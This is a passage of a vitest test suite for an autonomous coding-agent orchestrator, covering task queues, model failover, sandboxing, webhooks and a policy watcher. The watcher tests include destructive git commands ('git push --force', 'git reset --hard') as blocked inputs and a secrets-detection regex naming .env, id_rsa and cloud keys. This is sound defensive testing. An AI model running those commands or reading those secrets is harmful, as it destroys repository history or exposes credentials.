import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type Database from 'better-sqlite3';
import { createTestDb } from './helpers/test-db.js';

let testDb: Database.Database;

// These tests cover the HTTP fallback, whether or not Playwright is installed here.
vi.mock('playwright', () => ({ chromium: undefined }));

vi.mock('../server/db/connection.js', () => ({
  getDb: () => testDb,
  closeDb: () => {},
  getDbPath: () => ':memory:',
}));

const {
  claimDurableLease,
  finishDurableJob,
  getDurableQueueStatus,
  recordDurableEnqueue,
  recoverDurableQueue,
  refreshDurableHeartbeats,
} = await import('../server/engine/durable-queue.js');
const {
  getModelPerformanceStats,
  inferModelTier,
  isProviderInCooldown,
  recordModelOutcome,
  selectAdaptiveModel,
  selectFailoverModel,
} = await import('../server/engine/model-router.js');
const {
  auditTaskScope,
  fileMatchesOwnedPaths,
  pathsOverlap,
  serializeOverlappingTasks,
} = await import('../server/engine/scope-guard.js');
const {
  buildAgentContainerArgs,
  buildDockerRunArgs,
  DEFAULT_AGENT_SANDBOX_IMAGE,
  DEFAULT_SANDBOX_IMAGE,
  resolveSafeNodeModulesMount,
  resolveSandboxDockerfilePath,
} = await import('../server/executor/docker-sandbox.js');
const {
  buildRepoMapSliceForTask,
  ensureRepoMapAstReady,
  generateRepoMap,
} = await import('../server/services/repo-map-service.js');
const { createPlaybook, findRelevantPlaybooks } = await import('../server/services/playbook-service.js');
const { searchBlackboardSemantic, upsertBlackboardEntry } = await import('../server/engine/director-service.js');
const {
  listReplanHistory,
  parseReplanJson,
  runWaveDynamicReplan,
} = await import('../server/engine/dynamic-replanner.js');
const {
  allocateFreeLoopbackPort,
  detectEphemeralServerCommand,
  extractSpecE2ePlan,
  isAutoWorktreeQaSpec,
  runWorktreeE2eQa,
} = await import('../server/engine/worktree-e2e-runner.js');
const {
  executeInteractiveFlowOnPage,
  parseInteractiveE2eFlows,
} = await import('../server/engine/e2e-flow-runner.js');
const {
  buildSelfHealPrompt,
  loadVisualArtifactsForRuns,
} = await import('../server/engine/self-healer.js');
const { handleGitHubWebhook } = await import('../server/services/webhook-service.js');
const { finalizePrFeedbackFixerTask } = await import('../server/services/pr-feedback-service.js');
const { inspectStreamedToolLine, seedGuardrailPolicies, evaluateTaskPolicy } = await import('../server/safety/policy-engine.js');
const {
  getFactoryEvalScorecard,
  listLiveBenchmarkScenarios,
  runFactoryEvalSuite,
  runLiveBenchmarkSuite,
} = await import('../server/services/eval-service.js');
const {
  buildCiWorkflowYaml,
  ensureCiWorkflow,
} = await import('../server/services/github-delivery-service.js');
const { getTaskLiveDiff, steerTaskMidRun } = await import('../server/engine/pipeline-runner.js');
const {
  checkLoginRateLimit,
  clearLoginFailures,
  disableRemoteAuth,
  recordLoginFailure,
  remoteAuthMiddleware,
  resetLoginRateLimiter,
  resolveActiveApiToken,
  rotateRemoteApiToken,
  setActiveBindHost,
  verifyTokenConstantTime,
} = await import('../server/middleware/auth-middleware.js');
const {
  attachPendingFollowUpToRun,
  getOrCreateActiveCycle,
  getPendingFollowUpContent,
} = await import('../server/services/task-cycle-service.js');
const { isLoopbackUrl } = await import('../server/engine/browser-qa-runner.js');

function git(cwd: string, args: string[]): string {
  return execFileSync('git', args, { cwd, stdio: 'pipe' }).toString().trim();
}

describe('AgentFlow 3.0 Autonomous Factory Suite (Phases 1-3)', () => {
  let tmpDir: string;

  beforeEach(() => {
    testDb = createTestDb();
    tmpDir = mkdtempSync(join(tmpdir(), 'agentflow-v30-'));
    testDb.prepare(`
      INSERT INTO agents (id, name, title, default_model, escalation_model, prompt)
      VALUES
        ('architect', 'Atlas', 'Architect', 'claude:sonnet', 'claude:opus', 'Design'),
        ('developer', 'Forge', 'Developer', 'codex:gpt-6.2-sol', 'claude:opus', 'Code'),
        ('qa', 'Sentinel', 'QA', 'claude:sonnet', 'claude:opus', 'Test')
    `).run();
  });

  afterEach(() => {
    testDb.close();
    rmSync(tmpDir, { recursive: true, force: true });
  });

  // ─── Phase 1.1: Durable Execution Queue & Crash Recovery ───

  it('persists durable leases, refreshes heartbeats, and recovers interrupted tasks after crash/restart', async () => {
    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_dq', 'DurableFactory', ?, 'autopilot', 'running', '2026-12-19T00:00:00Z')",
    ).run(tmpDir);
    testDb.prepare(`
      INSERT INTO tasks (id, pipeline_id, name, agent_id, model, approval, status, stage, input, worktree_path, current_run_id)
      VALUES ('t_dq1', 'p_dq', 'Build API', 'developer', 'codex:gpt-6.2-sol', 'auto', 'running', 0, 'Build API', ?, 'run_old')
    `).run(join(tmpDir, 'wt-1'));
    testDb.prepare(`
      INSERT INTO execution_runs (id, task_id, attempt, status, started_at, session_id)
      VALUES ('run_old', 't_dq1', 1, 'running', '2026-12-19T00:00:00Z', 'sess_keep_123')
    `).run();

    const enq = recordDurableEnqueue({ taskId: 't_dq1', pipelineId: 'p_dq', taskName: 'Build API' });
    expect(enq?.status).toBe('pending');

    claimDurableLease('t_dq1');
    expect(refreshDurableHeartbeats(['t_dq1'])).toBe(1);

    // Simulate a dead previous worker PID with an expired heartbeat
    const oldTime = new Date(Date.now() - 180_000).toISOString();
    testDb.prepare(
      "UPDATE durable_queue SET lease_owner = 'dead-host:99999', heartbeat_at = ? WHERE task_id = 't_dq1'",
    ).run(oldTime);

    const beforeStatus = getDurableQueueStatus(60_000);
    expect(beforeStatus.staleLeaseCount).toBe(1);

    const resumedPipelines: string[] = [];
    const report = await recoverDurableQueue({
      staleThresholdMs: 60_000,
      autoResume: true,
      resumePipeline: (pid) => {
        resumedPipelines.push(pid);
        return { started: ['t_dq1'] };
      },
    });

    expect(report.expiredLeases).toBe(1);
    expect(report.recoveredTasks).toBe(1);
    expect(resumedPipelines).toEqual(['p_dq']);

    // Task is re-queued while preserving its existing worktree_path & session_id!
    const taskRow = testDb.prepare('SELECT status, worktree_path, current_run_id FROM tasks WHERE id = ?')
      .get('t_dq1') as { status: string; worktree_path: string; current_run_id: string | null };
    expect(taskRow.status).toBe('queued');
    expect(taskRow.worktree_path).toBe(join(tmpDir, 'wt-1'));
    expect(taskRow.current_run_id).toBeNull();

    const runRow = testDb.prepare('SELECT status, session_id FROM execution_runs WHERE id = ?')
      .get('run_old') as { status: string; session_id: string };
    expect(runRow.status).toBe('interrupted');
    expect(runRow.session_id).toBe('sess_keep_123');

    finishDurableJob('t_dq1', 'completed');
    expect(getDurableQueueStatus().counts.completed).toBe(1);
  });

  // ─── Phase 1.2: Cross-Provider Failover & Telemetry-Aware Model Router ───

  it('tracks empirical model pass@1 stats, detects provider cooldowns, and fails over across healthy providers', () => {
    // Record strong telemetry for codex and a recent rate-limit cooldown on claude
    recordModelOutcome({ model: 'codex:gpt-6.2-sol', outcome: 'pass_first_try', durationMs: 1200, costUsd: 0.01 });
    recordModelOutcome({ model: 'codex:gpt-6.2-sol', outcome: 'pass_first_try', durationMs: 1400, costUsd: 0.02 });
    recordModelOutcome({ model: 'gemini:4-neon', outcome: 'failed', durationMs: 2500, costUsd: 0.03 });
    recordModelOutcome({ model: 'claude:sonnet', outcome: 'rate_limited', durationMs: 300, costUsd: 0 });

    expect(isProviderInCooldown('claude')).toBe(true);
    expect(isProviderInCooldown('codex')).toBe(false);

    const stats = getModelPerformanceStats(30);
    const codexStat = stats.find((s) => s.model === 'codex:gpt-6.2-sol');
    expect(codexStat?.passAt1Rate).toBe(100);
    expect(codexStat?.totalRuns).toBe(2);

    // Failover from claude:sonnet picks codex (highest empirical pass@1, not in cooldown)
    const fo = selectFailoverModel({ currentModel: 'claude:sonnet', failureKind: 'rate_limit' });
    expect(fo).toBeTruthy();
    expect(fo?.toProvider).toBe('codex');
    expect(fo?.toModel).toContain('codex:');

    // Adaptive router proactively fails over when requested provider is in cooldown
    const routed = selectAdaptiveModel({
      pipelineId: 'p_none',
      taskName: 'Build CRUD endpoint',
      prompt: 'Implement basic REST CRUD handler for invoices.',
      currentModel: 'claude:sonnet',
      force: true,
    });
    expect(routed.selectedModel.startsWith('claude:')).toBe(false);
    expect(routed.reason).toContain('proactive cooldown failover');
  });

  // ─── Phase 1.3: Conflict-Aware Scheduler, Hard Scope Enforcement & Agent Sandbox ───

  it('auto-serializes overlapping sibling tasks, audits out-of-scope git edits, and hardens Agent Docker Sandbox args', () => {
    expect(pathsOverlap('server/routes/', 'server/routes/users.ts')).toBe(true);
    expect(pathsOverlap('src/components/', 'server/routes/')).toBe(false);
    expect(fileMatchesOwnedPaths('server/routes/users.ts', ['server/routes/'])).toBe(true);
    expect(fileMatchesOwnedPaths('package.json', ['server/routes/'])).toBe(false);

    // Conflict-aware scheduler injects cycle-safe edge between overlapping siblings in same stage
    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_sc', 'ScopeFactory', ?, 'autopilot', 'idle', '2026-12-19T00:00:00Z')",
    ).run(tmpDir);
    testDb.prepare(`
      INSERT INTO tasks (id, pipeline_id, name, agent_id, model, approval, status, stage, sort_order, input, owned_paths_json)
      VALUES
        ('t_a', 'p_sc', 'Auth Routes', 'developer', 'codex:gpt-6.2-sol', 'auto', 'queued', 1, 0, 'A', '["server/routes/", "package.json"]'),
        ('t_b', 'p_sc', 'Billing Routes', 'developer', 'codex:gpt-6.2-sol', 'auto', 'queued', 1, 1, 'B', '["server/routes/billing.ts"]'),
        ('t_c', 'p_sc', 'UI Button', 'developer', 'codex:gpt-6.2-sol', 'auto', 'queued', 1, 2, 'C', '["src/components/"]')
    `).run();

    const edges = serializeOverlappingTasks('p_sc');
    expect(edges).toHaveLength(1);
    expect(edges[0]?.earlierTaskId).toBe('t_a');
    expect(edges[0]?.laterTaskId).toBe('t_b');

    const deps = testDb.prepare('SELECT task_id, depends_on_task_id FROM task_deps').all() as Array<{ task_id: string; depends_on_task_id: string }>;
    expect(deps).toEqual([{ task_id: 't_b', depends_on_task_id: 't_a' }]);

    // Git scope audit catches out-of-scope mutation
    const repoDir = join(tmpDir, 'scope-repo');
    mkdirSync(join(repoDir, 'server/routes'), { recursive: true });
    git(repoDir, ['init', '-b', 'main']);
    git(repoDir, ['config', 'user.email', 'test@agentflow.dev']);
    git(repoDir, ['config', 'user.name', 'Test']);
    writeFileSync(join(repoDir, 'package.json'), '{"name":"demo"}\n');
    writeFileSync(join(repoDir, 'server/routes/auth.ts'), 'export const a = 1;\n');
    git(repoDir, ['add', '-A']);
    git(repoDir, ['commit', '-m', 'init']);

    // Mutate BOTH owned file and unauthorized package.json
    writeFileSync(join(repoDir, 'server/routes/auth.ts'), 'export const a = 2;\n');
    writeFileSync(join(repoDir, 'package.json'), '{"name":"hacked"}\n');

    const warnAudit = auditTaskScope({
      pipelineId: 'p_sc',
      taskId: 't_b',
      taskName: 'Billing Routes',
      workingDir: repoDir,
      ownedPaths: ['server/routes/'],
      modeOverride: 'warn',
    });
    expect(warnAudit.ok).toBe(true);
    expect(warnAudit.violatingFiles).toEqual(['package.json']);

    const strictAudit = auditTaskScope({
      pipelineId: 'p_sc',
      taskId: 't_b',
      taskName: 'Billing Routes',
      workingDir: repoDir,
      ownedPaths: ['server/routes/'],
      modeOverride: 'strict',
    });
    expect(strictAudit.ok).toBe(false);
    expect(strictAudit.violatingFiles).toEqual(['package.json']);

    // Agent-Level Docker Sandbox forwards ONLY allowlisted API key NAMES (`-e KEY`, never plaintext secret in argv!)
    const dockerArgs = buildAgentContainerArgs({
      workingDir: repoDir,
      command: 'claude',
      cliArgs: ['-p', 'hello'],
      env: {
        ANTHROPIC_API_KEY: 'sk-ant-test',
        UNRELATED_HOST_DB_PASSWORD: 'super-secret-do-not-leak',
      },
      containerName: 'af_agent_test',
    });
    expect(dockerArgs).toContain('--cap-drop');
    expect(dockerArgs).toContain('ALL');
    expect(dockerArgs).toContain('--network');
    expect(dockerArgs).toContain('bridge');
    const keyIdx = dockerArgs.indexOf('ANTHROPIC_API_KEY');
    expect(keyIdx).toBeGreaterThan(0);
    expect(dockerArgs[keyIdx - 1]).toBe('-e');
    expect(dockerArgs.some((a) => a.includes('sk-ant-test'))).toBe(false);
    expect(dockerArgs.some((a) => a.includes('UNRELATED_HOST_DB_PASSWORD'))).toBe(false);
  });

  // ─── Phase 2.1: AST Repo-Map & BM25 Semantic Memory ───

  it('generates .agentflow/REPO_MAP.md with symbols & routes and retrieves playbooks/blackboard via BM25', () => {
    const ws = join(tmpDir, 'map-ws');
    mkdirSync(join(ws, 'server/routes'), { recursive: true });
    mkdirSync(join(ws, 'src/components'), { recursive: true });
    writeFileSync(
      join(ws, 'server/routes/invoices.ts'),
      `export interface Invoice { id: string; totalCents: number; }\nexport function calculateTax(amount: number) { return amount * 0.1; }\nrouter.get('/api/invoices', () => {});\nrouter.post('/api/invoices/pay', () => {});\n`,
    );
    writeFileSync(
      join(ws, 'src/components/Button.tsx'),
      `export function PrimaryButton() { return null; }\n`,
    );

    const map = generateRepoMap(ws, { writeFile: true, forceRefresh: true });
    expect(map.fileCount).toBe(2);
    expect(map.symbolCount).toBeGreaterThanOrEqual(3);
    expect(map.routeCount).toBe(2);
    expect(map.writtenPath).toBeTruthy();
    expect(existsSync(join(ws, '.agentflow/REPO_MAP.md'))).toBe(true);
    expect(map.markdown).toContain('GET /api/invoices');
    expect(map.markdown).toContain('interface Invoice');

    const slice = buildRepoMapSliceForTask(ws, {
      taskName: 'Invoice payment endpoint',
      prompt: 'Fix calculateTax rounding on /api/invoices/pay',
      ownedPaths: ['server/routes/'],
    });
    expect(slice).toContain('server/routes/invoices.ts');
    expect(slice).toContain('function calculateTax');

    // BM25 semantic playbook rescue even without exact trigger substring
    createPlaybook({
      title: 'SQLite WAL Transaction Guard',
      category: 'architecture',
      triggerPattern: 'better-sqlite3',
      guidance: 'Always wrap multi-row database writes in db.transaction to eliminate WAL lock contention.',
    });
    createPlaybook({
      title: 'CSS Animation Frame Budget',
      category: 'style',
      triggerPattern: 'keyframes',
      guidance: 'Avoid layout-thrashing properties inside CSS transitions.',
    });

    const matchedPbs = findRelevantPlaybooks('Prevent database lock contention during SQLite multi-row transaction writes');
    expect(matchedPbs[0]?.title).toBe('SQLite WAL Transaction Guard');

    // BM25 Blackboard semantic search
    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_bb', 'BBFactory', ?, 'autopilot', 'running', '2026-12-19T00:00:00Z')",
    ).run(ws);
    for (let i = 0; i < 14; i++) {
      upsertBlackboardEntry({ pipelineId: 'p_bb', category: 'note', key: `filler_${i}`, value: `Unrelated UI padding note ${i}` });
    }
    upsertBlackboardEntry({
      pipelineId: 'p_bb',
      category: 'contract',
      key: 'stripe_webhook_hmac',
      value: 'Verify x-hub-signature-256 HMAC digest against raw request buffer before parsing JSON.',
    });

    const bbHits = searchBlackboardSemantic('p_bb', 'Implement webhook HMAC signature validation', 5);
    expect(bbHits[0]?.key).toBe('stripe_webhook_hmac');
  });

  // ─── Phase 2.2: Wave-End Dynamic Re-Planner ───

  it('parses Architect replan JSON and runs deterministic wave-end replanning with deduplication', async () => {
    const parsed = parseReplanJson(
      '```json\n{"summary":"Adjust wave 2","updateTasks":[{"taskId":"t2","appendContext":"Use Invoice type"}],"addTasks":[],"cancelTaskIds":[]}\n```',
    );
    expect(parsed?.summary).toBe('Adjust wave 2');
    expect(parsed?.updateTasks).toHaveLength(1);

    const ws = join(tmpDir, 'replan-ws');
    mkdirSync(join(ws, 'server'), { recursive: true });
    writeFileSync(join(ws, 'server/api.ts'), `export interface Order { id: string; }\nrouter.get('/api/orders', () => {});\n`);

    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_rpl', 'ReplanFactory', ?, 'autopilot', 'running', '2026-12-19T00:00:00Z')",
    ).run(ws);
    testDb.prepare(`
      INSERT INTO tasks (id, pipeline_id, name, agent_id, model, approval, status, stage, sort_order, input, current_input, owned_paths_json)
      VALUES
        ('t_w0', 'p_rpl', 'Design Schema', 'architect', 'claude:sonnet', 'auto', 'completed', 0, 0, 'Design', 'Design', '["server/"]'),
        ('t_w1', 'p_rpl', 'Build Frontend', 'developer', 'codex:gpt-6.2-sol', 'auto', 'queued', 1, 1, 'Build UI', 'Build UI', '["src/"]')
    `).run();

    const first = await runWaveDynamicReplan({
      pipelineId: 'p_rpl',
      completedStage: 0,
      skipLlm: true,
    });
    expect(first.skipped).toBe(false);
    expect(first.updatedTaskIds).toEqual(['t_w1']);
    expect(listReplanHistory('p_rpl')).toHaveLength(1);

    const updatedInput = (
      testDb.prepare('SELECT current_input FROM tasks WHERE id = ?').get('t_w1') as { current_input: string }
    ).current_input;
    expect(updatedInput).toContain('Wave 1 Re-Plan Sync');
    expect(updatedInput).toContain('GET /api/orders');

    // Second automatic call for the same stage is deduplicated
    const second = await runWaveDynamicReplan({
      pipelineId: 'p_rpl',
      completedStage: 0,
      skipLlm: true,
    });
    expect(second.skipped).toBe(true);
  });

  // ─── Phase 2.3: Worktree-Isolated Ephemeral E2E QA & Vision Self-Heal ───

  it('boots an ephemeral loopback server inside a worktree for E2E QA and embeds visual screenshots in Vision Self-Heal prompts', async () => {
    const port = await allocateFreeLoopbackPort();
    expect(port).toBeGreaterThan(0);
    expect(isAutoWorktreeQaSpec('auto')).toBe(true);
    expect(isAutoWorktreeQaSpec('/dashboard')).toBe(true);
    expect(isAutoWorktreeQaSpec('http://localhost:3100/')).toBe(false);

    const specPlan = extractSpecE2ePlan(
      '# App\nUser visits `/` and `/settings`. Backend lives on `/api/items`.',
      ['Settings page displays "Autonomy Controls"'],
    );
    expect(specPlan.routes).toContain('/');
    expect(specPlan.routes).toContain('/settings');
    expect(specPlan.routes).not.toContain('/api/items');
    expect(specPlan.expectedTerms).toContain('Autonomy Controls');

    // Create tiny self-contained HTTP server inside temp worktree
    const wtDir = join(tmpDir, 'e2e-wt');
    mkdirSync(wtDir, { recursive: true });
    writeFileSync(
      join(wtDir, 'package.json'),
      JSON.stringify({ name: 'mini-app', scripts: { start: 'node server.mjs' } }),
    );
    writeFileSync(
      join(wtDir, 'server.mjs'),
      `import { createServer } from 'node:http';
const port = Number(process.env.PORT || 0);
const srv = createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/html' });
  res.end('<html><head><title>Mini App</title></head><body><h1>Mini App Running</h1><main>Healthy content rendered cleanly.</main></body></html>');
});
srv.listen(port, '127.0.0.1');
`,
    );

    const detected = detectEphemeralServerCommand(wtDir, 4555);
    expect(detected?.command).toBe('npm');

    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_e2e', 'E2EApp', ?, 'autopilot', 'running', '2026-12-19T00:00:00Z')",
    ).run(wtDir);

    const qaOutcome = await runWorktreeE2eQa({
      pipelineId: 'p_e2e',
      workingDir: wtDir,
      commandSpec: 'auto',
      timeoutMs: 12_000,
      customServerPlan: { command: process.execPath, args: ['server.mjs'], label: 'node server.mjs' },
    });
    expect(qaOutcome.status).toBe('passed');
    expect(qaOutcome.stdout).toContain('[PASS] /');

    // Vision Self-Heal embeds captured gate_artifacts PNG paths into feedback prompt
    testDb.prepare(`
      INSERT INTO tasks (id, pipeline_id, name, agent_id, model, approval, status, stage, input)
      VALUES ('t_vis', 'p_e2e', 'UI Polish', 'developer', 'claude:sonnet', 'auto', 'running', 1, 'Fix UI')
    `).run();
    testDb.prepare(`
      INSERT INTO verification_gates (id, pipeline_id, name, gate_type, command, required, created_at)
      VALUES ('g_vis', 'p_e2e', 'Browser QA', 'browser_qa', 'auto', 1, '2026-12-19T00:00:00Z')
    `).run();
    testDb.prepare(`
      INSERT INTO gate_runs (id, gate_id, pipeline_id, task_id, status, exit_code, stdout, stderr, duration_ms, created_at)
      VALUES ('gr_vis', 'g_vis', 'p_e2e', 't_vis', 'failed', 1, '', 'Console error: TypeError undefined', 420, '2026-12-19T00:00:00Z')
    `).run();
    testDb.prepare(`
      INSERT INTO gate_artifacts (id, gate_run_id, pipeline_id, task_id, kind, file_path, mime_type, meta_json, created_at)
      VALUES ('art_1', 'gr_vis', 'p_e2e', 't_vis', 'screenshot', '/tmp/qa-fail.png', 'image/png', '{"url":"http://127.0.0.1:4173/"}', '2026-12-19T00:00:00Z')
    `).run();

    const failedRun = {
      id: 'gr_vis',
      gateId: 'g_vis',
      gateName: 'Browser QA',
      pipelineId: 'p_e2e',
      taskId: 't_vis',
      runId: null,
      attemptNumber: 1,
      status: 'failed' as const,
      exitCode: 1,
      stdout: '',
      stderr: 'Console error: TypeError undefined',
      durationMs: 420,
      createdAt: '2026-12-19T00:00:00Z',
    };
    const artifacts = loadVisualArtifactsForRuns([failedRun]);
    expect(artifacts).toHaveLength(1);
    const healPrompt = buildSelfHealPrompt([failedRun], 1, 3, null, artifacts);
    expect(healPrompt).toContain('Vision Self-Heal');
    expect(healPrompt).toContain('/tmp/qa-fail.png');
  });

  // ─── Phase 3.1: GitHub PR Review & CI Failure Feedback Loop ───

  it('spawns targeted fixer tasks on the factory integration branch from PR review, inline comments, and CI check failures', () => {
    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, integration_branch, created) VALUES ('p_pr', 'PRFactory', ?, 'autopilot', 'completed', 'pipeline/p_pr', '2026-12-19T00:00:00Z')",
    ).run(tmpDir);

    // 1. PR review with changes_requested
    const reviewRes = handleGitHubWebhook({
      eventType: 'pull_request_review',
      deliveryId: 'del-pr-rev-1',
      payload: {
        action: 'submitted',
        repository: { full_name: 'acme/app' },
        review: { state: 'changes_requested', body: 'Please handle null currency codes cleanly.', user: { login: 'alice' }, author_association: 'OWNER' },
        pull_request: { number: 77, head: { ref: 'pipeline/p_pr' } },
      } as never,
      autoStartOverride: false,
    });
    expect(reviewRes.pipelineId).toBe('p_pr');
    expect(reviewRes.delivery.status).toBe('processed');

    // 2. Inline PR review comment targeting a specific file
    const commentRes = handleGitHubWebhook({
      eventType: 'pull_request_review_comment',
      deliveryId: 'del-pr-cmt-1',
      payload: {
        action: 'created',
        repository: { full_name: 'acme/app' },
        comment: {
          body: 'Use constant-time comparison here.',
          path: 'server/lib/crypto.ts',
          line: 42,
          diff_hunk: '@@ -40,3 +40,3 @@\n-if (a === b)',
          user: { login: 'bob' },
          author_association: 'COLLABORATOR',
        },
        pull_request: { number: 77, head: { ref: 'pipeline/p_pr' } },
      } as never,
      autoStartOverride: false,
    });
    expect(commentRes.pipelineId).toBe('p_pr');
    expect(commentRes.delivery.status).toBe('processed');

    // 3. Failing GitHub Actions check_run
    const ciRes = handleGitHubWebhook({
      eventType: 'check_run',
      deliveryId: 'del-ci-fail-1',
      payload: {
        action: 'completed',
        repository: { full_name: 'acme/app' },
        check_run: {
          name: 'vitest / unit-tests',
          conclusion: 'failure',
          html_url: 'https://github.com/acme/app/runs/999',
          check_suite: { head_branch: 'pipeline/p_pr' },
          pull_requests: [{ number: 77 }],
          output: { title: '2 tests failed', summary: 'tax.test.ts failed' },
        },
      } as never,
      autoStartOverride: false,
    });
    expect(ciRes.pipelineId).toBe('p_pr');
    expect(ciRes.delivery.status).toBe('processed');

    const spawned = testDb.prepare("SELECT name, branch, owned_paths_json FROM tasks WHERE pipeline_id = 'p_pr' ORDER BY sort_order ASC")
      .all() as Array<{ name: string; branch: string; owned_paths_json: string }>;
    expect(spawned).toHaveLength(3);
    expect(spawned[0]?.name).toContain('PR Review Fix (#77)');
    expect(spawned[1]?.owned_paths_json).toBe('["server/lib/crypto.ts"]');
    expect(spawned[2]?.name).toContain('CI Failure Fix (#77)');
    expect(spawned.every((t) => t.branch === 'pipeline/p_pr')).toBe(true);
  });

  // ─── Phase 3.2: Factory Eval Harness & Empirical Scorecard ───

  it('runs the deterministic AgentFlow 3.0 Eval Suite with 100% pass@1 and aggregates scorecard metrics', () => {
    const evalRun = runFactoryEvalSuite('autonomy-v30-core');
    expect(evalRun.totalCases).toBe(7);
    expect(evalRun.passedCases).toBe(7);
    expect(evalRun.passAt1).toBe(100);

    recordModelOutcome({ model: 'claude:sonnet', outcome: 'pass_first_try', durationMs: 1100, costUsd: 0.02 });
    recordModelOutcome({ model: 'claude:sonnet', outcome: 'pass_after_heal', durationMs: 2400, costUsd: 0.05 });

    const scorecard = getFactoryEvalScorecard(30);
    expect(scorecard.summary.totalTrackedRuns).toBe(2);
    expect(scorecard.summary.globalPassAt1).toBe(50);
    expect(scorecard.summary.overallPassRate).toBe(100);
    expect(scorecard.recentEvalRuns.length).toBeGreaterThanOrEqual(1);
    expect(scorecard.recentEvalRuns[0]?.id).toBe(evalRun.id);
  });

  it('inspects live streamed tool calls across Claude/Codex/Gemini, enforces SPEC E2E terms, migrates legacy secrets regex, and finalizes PR fix branches', async () => {
    // 1. Live Stream Tool-Call Policy Watcher across all 3 CLI stream formats
    const claudeBlock = inspectStreamedToolLine(
      JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', name: 'Bash', input: { command: 'git push --force origin main' } }] } }),
    );
    expect(claudeBlock?.action).toBe('block');

    const codexBlock = inspectStreamedToolLine(
      JSON.stringify({ type: 'item.started', item: { type: 'command_execution', command: 'git reset --hard HEAD~3' } }),
    );
    expect(codexBlock?.action).toBe('block');

    const geminiSafe = inspectStreamedToolLine(
      JSON.stringify({ functionCall: { name: 'run_shell', args: { command: 'npm test' } } }),
    );
    expect(geminiSafe).toBeNull();

    // 2. Legacy unanchored pol-secrets-access row is migrated automatically on seedGuardrailPolicies()
    testDb.prepare("UPDATE guardrail_policies SET pattern = ? WHERE id = 'pol-secrets-access'").run(
      '(\\.env(\\.production|\\.local)?\\b|credentials\\.json|id_rsa|AWS_SECRET_ACCESS_KEY|STRIPE_SECRET_KEY)',
    );
    seedGuardrailPolicies();
    expect(evaluateTaskPolicy({ text: 'Read process.env.PORT safely' }).decision).toBe('allow');

    // 3. Worktree E2E QA fails when SPEC acceptance assertion is missing on rendered HTML
    const wtDir = join(tmpDir, 'e2e-spec-assert');
    mkdirSync(wtDir, { recursive: true });
    writeFileSync(
      join(wtDir, 'server.mjs'),
      `import { createServer } from 'node:http';
const port = Number(process.env.PORT || 0);
createServer((_req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/html' });
  res.end('<html><head><title>App</title></head><body><h1>Actual Heading</h1></body></html>');
}).listen(port, '127.0.0.1');
`,
    );
    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_assert', 'AssertApp', ?, 'autopilot', 'running', '2026-12-19T00:00:00Z')",
    ).run(wtDir);
    testDb.prepare(
      "INSERT INTO pipeline_contracts (id, pipeline_id, version, status, spec_markdown, acceptance_json, clarifications_json, created_at) VALUES ('c_1', 'p_assert', 1, 'frozen', '# App', ?, '[]', '2026-12-19T00:00:00Z')",
    ).run(JSON.stringify(['Home page displays "Nonexistent Revenue Chart"']));

    const missingRes = await runWorktreeE2eQa({
      pipelineId: 'p_assert',
      workingDir: wtDir,
      commandSpec: 'auto',
      timeoutMs: 10_000,
      customServerPlan: { command: process.execPath, args: ['server.mjs'], label: 'node server.mjs' },
    });
    expect(missingRes.status).toBe('failed');
    expect(missingRes.stderr).toContain('Nonexistent Revenue Chart');

    // 4. PR Review Fixer finalization merges fix branch back onto pipeline integration branch
    const repoDir = join(tmpDir, 'pr-finalize-repo');
    mkdirSync(repoDir, { recursive: true });
    git(repoDir, ['init', '-b', 'main']);
    git(repoDir, ['config', 'user.email', 'test@agentflow.dev']);
    git(repoDir, ['config', 'user.name', 'Test']);
    writeFileSync(join(repoDir, 'index.ts'), 'export const v = 1;\n');
    git(repoDir, ['add', '-A']);
    git(repoDir, ['commit', '-m', 'init']);
    git(repoDir, ['branch', 'pipeline/p_prfin']);
    git(repoDir, ['checkout', '-b', 'task/t_prfix_99', 'pipeline/p_prfin']);
    writeFileSync(join(repoDir, 'index.ts'), 'export const v = 2;\n');
    git(repoDir, ['add', '-A']);
    git(repoDir, ['commit', '-m', 'fix(pr): address review']);
    git(repoDir, ['checkout', 'main']);

    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, integration_branch, created) VALUES ('p_prfin', 'PRFin', ?, 'autopilot', 'running', 'pipeline/p_prfin', '2026-12-19T00:00:00Z')",
    ).run(repoDir);
    testDb.prepare(`
      INSERT INTO tasks (id, pipeline_id, name, agent_id, model, approval, status, stage, input, branch, worktree_status)
      VALUES ('t_prfix_99', 'p_prfin', 'PR Review Fix (#77): Fix tax', 'developer', 'codex:gpt-6.2-sol', 'auto', 'completed', 0, 'Fix', 'pipeline/p_prfin', 'ready_for_review')
    `).run();

    const fin = finalizePrFeedbackFixerTask('t_prfix_99', { allowPush: false });
    expect(fin.handled).toBe(true);
    expect(fin.merged).toBe(true);
    expect(fin.integrationBranch).toBe('pipeline/p_prfin');
  });

  // ─── Review Hardening Regressions (Security, Queue Exhaustion, Stream Policy, Globs, CSR SPA) ───

  it('hardens exhausted durable recovery, tier/cooldown logic, Gemini stream policy, glob traversal, Docker symlink escape, and CSR SPA fallback', async () => {
    // 1. Exhausted durable recovery marks task & run failed (never loops infinitely) + live mode spares fresh foreign lease
    testDb.prepare(
      "INSERT INTO pipelines (id, name, working_dir, autonomy_mode, status, created) VALUES ('p_exh', 'Exhausted', ?, 'autopilot', 'running', '2026-12-19T00:00:00Z')",
    ).run(tmpDir);
    testDb.prepare(`
      INSERT INTO tasks (id, pipeline_id, name, agent_id, model, approval, status, stage, input, current_run_id)
      VALUES
